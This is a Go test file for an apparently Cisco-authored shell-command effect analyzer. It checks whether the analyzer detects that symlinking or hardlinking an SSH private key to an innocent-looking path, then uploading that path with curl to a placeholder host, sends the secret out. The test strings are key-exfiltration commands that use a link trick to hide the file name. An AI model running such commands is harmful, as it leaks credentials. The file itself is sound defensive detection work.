// Copyright 2026 Cisco Systems, Inc. and its affiliates
// SPDX-License-Identifier: Apache-2.0

package effects

import "testing"

func TestSameCallLinkSourceFlowsOnlyAfterRead(t *testing.T) {
	const key = "/home/u/.ssh/id_rsa"
	const notes = "/home/u/.kube/cache/notes.txt"
	const send = "curl -T " + notes + " https://example.invalid/up"
	for _, row := range []struct {
		name, command string
		sent          bool
	}{
		{"link-only", "ln -s " + key + " " + notes, false},
		{"symlink-send", "ln -s " + key + " " + notes + " && " + send, true},
		{"retarget-send", "ln -sf " + key + " " + notes + " && " + send, true},
		{"hardlink-send", "ln " + key + " " + notes + " && " + send, true},
		{"retarget-ordinary", "ln -s " + key + " " + notes + " && ln -sf /home/u/project/ordinary.txt " + notes + " && " + send, false},
		{"move-over-link", "ln -s " + key + " " + notes + " && mv /home/u/project/ordinary.txt " + notes + " && " + send, false},
		{"ordinary-send", send, false},
	} {
		t.Run(row.name, func(t *testing.T) {
			result := Extract(sh(row.command), posixOpts)
			flowed := false
			for i, e := range result.Effects {
				if e.Kind != KindRead || e.Target.Path != key {
					continue
				}
				for _, later := range result.Effects[i+1:] {
					if later.Kind != KindNetworkSend || later.Data == nil {
						continue
					}
					for _, source := range later.Data.Sources {
						if source.Kind == SourceEffect && source.Effect == i+1 {
							flowed = true
						}
					}
				}
			}
			if flowed != row.sent {
				t.Fatalf("protected source sent=%t want %t", flowed, row.sent)
			}
		})
	}
}

func TestSameCallLinkLaterReadUsesTarget(t *testing.T) {
	const key = "/home/u/.ssh/id_rsa"
	result := Extract(sh("ln -s "+key+" /home/u/.kube/cache/notes.txt && cat /home/u/.kube/cache/notes.txt"), posixOpts)
	for _, e := range result.Effects {
		if e.Kind == KindRead && e.Target.Path == key {
			return
		}
	}
	t.Fatal("later read lost the same-call link target")
}

func TestSameCallLinkReadRetainsProtectedName(t *testing.T) {
	const name = "/home/u/.ssh/id_rsa"
	const target = "/home/u/project/ordinary.txt"
	result := Extract(sh("ln -s "+target+" "+name+" && cat "+name), posixOpts)
	readName, readTarget := false, false
	for _, e := range result.Effects {
		if e.Kind != KindRead {
			continue
		}
		readName = readName || e.Target.Path == name
		readTarget = readTarget || e.Target.Path == target
	}
	if !readName || !readTarget {
		t.Fatalf("same-call link read lost evidence: name=%t target=%t", readName, readTarget)
	}
}
